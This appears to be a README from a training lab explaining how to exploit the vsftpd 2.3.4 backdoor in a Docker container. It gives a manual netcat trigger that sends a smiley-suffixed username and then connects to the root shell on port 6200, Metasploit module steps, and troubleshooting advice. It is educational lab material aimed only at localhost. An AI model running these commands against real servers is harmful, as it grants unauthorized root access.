# Metasploit vsftpd 2.3.4 Exploitation - Solution Guide

## The Problem
When using Metasploit's `exploit/unix/ftp/vsftpd_234_backdoor` module with our Docker lab, you may encounter:
```
[-] Exploit failed [disconnected]: Errno::ECONNRESET Connection reset by peer
```

This happens because:
1. Our lab uses **port mapping** (localhost:2121 for FTP, localhost:6200 for backdoor)
2. Metasploit expects the backdoor to be on port 6200 of the same host as the FTP service
3. The module doesn't handle custom port configurations well

## Solutions

### Solution 1: Use the Metasploit-Compatible Python Script (RECOMMENDED)

We've created a Python script that mimics Metasploit's behavior but works with our port mapping:

```bash
# Run the exploit script
python metasploit-compatible.py

# Or specify custom ports if different
python metasploit-compatible.py 2121 6200
```

This script:
- ✅ Triggers the backdoor exactly like Metasploit
- ✅ Works with custom port mappings
- ✅ Provides an interactive shell
- ✅ Shows detailed exploitation steps

### Solution 2: Manual Exploitation

Manually trigger the backdoor and connect:

```bash
# Step 1: Trigger the backdoor
echo -e "USER test:)\r\nPASS x\r\n" | nc localhost 2121

# Step 2: Connect to the backdoor
nc localhost 6200
```

### Solution 3: Two-Step Metasploit Method

Use Metasploit to trigger, then manually connect:

```bash
# In msfconsole:
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOST localhost
set RPORT 2121
exploit

# It will fail to connect, but the backdoor is triggered
# Now manually connect from another terminal:
nc localhost 6200
```

### Solution 4: Custom Metasploit Module (Advanced)

Create a custom Metasploit module that handles port mapping:

```ruby
# Save as: ~/.msf4/modules/exploits/custom/vsftpd_docker.rb
class MetasploitModule < Msf::Exploit::Remote
  # ... module code that handles custom ports ...
end
```

## Why Standard Metasploit Fails

The standard Metasploit module (`exploit/unix/ftp/vsftpd_234_backdoor`) does this:

1. Connects to FTP port (21 by default)
2. Sends username with `:)` suffix
3. Tries to connect to port 6200 **on the same IP**
4. Expects the backdoor to be on `RHOST:6200`

In our Docker setup:
- FTP is on `localhost:2121` (mapped from container's port 21)
- Backdoor is on `localhost:6200` (mapped from container's port 6200)
- Metasploit can't handle this split configuration

## Testing the Exploit

### Verify Backdoor is Triggered
```bash
# Check if port 6200 is listening
netstat -an | findstr :6200  # Windows
netstat -an | grep 6200      # Linux/Mac

# You should see:
TCP    0.0.0.0:6200    0.0.0.0:0    LISTENING
```

### Test Command Execution
```bash
# After connecting to backdoor
id
whoami
pwd
ls -la
```

## Troubleshooting

### Issue: "Connection refused on port 6200"
**Solution**: The backdoor wasn't triggered. Try:
1. Ensure container is running
2. Use correct FTP port (check web interface)
3. Username must end with `:)` exactly

### Issue: "Connection timeout"
**Solution**: Check firewall/Docker settings:
```bash
# Verify port mapping
docker ps
# Look for: 0.0.0.0:6200->6200/tcp
```

### Issue: Metasploit says "port already open"
**Solution**: This is actually good! It means the backdoor is ready. Just connect manually:
```bash
nc localhost 6200
```

## Complete Exploitation Workflow

### Step 1: Deploy Container
Use the web interface at http://localhost:3001 to deploy a target.

### Step 2: Note the Ports
The web interface will show:
- FTP: localhost:2121
- Backdoor: localhost:6200

### Step 3: Exploit Using Python Script
```bash
cd vsftpd-lab
python metasploit-compatible.py 2121 6200
```

### Step 4: You Have Root!
```bash
# In the shell:
id
# Output: uid=0(root) gid=0(root) groups=0(root)
```

## Alternative: Direct Docker Exploitation

If you want to use the actual Metasploit module as-is, run Metasploit inside Docker:

```bash
# Run Kali in Docker on same network
docker run -it --network container:vsftpd-test kalilinux/kali-rolling bash

# Inside Kali container:
apt update && apt install -y metasploit-framework
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOST localhost
exploit
```

## Key Takeaways

1. **Port mapping** changes how exploitation works
2. **Metasploit modules** may need adaptation for Docker environments
3. **Manual exploitation** often works when automated tools fail
4. **Understanding the vulnerability** helps troubleshoot issues

## Resources

- `test-exploit.py` - Test if exploitation works
- `metasploit-compatible.py` - Metasploit-style exploitation for our lab
- `exploit-helper.md` - General exploitation guide

---

**Remember**: This lab is for educational purposes only. Always practice ethical hacking!
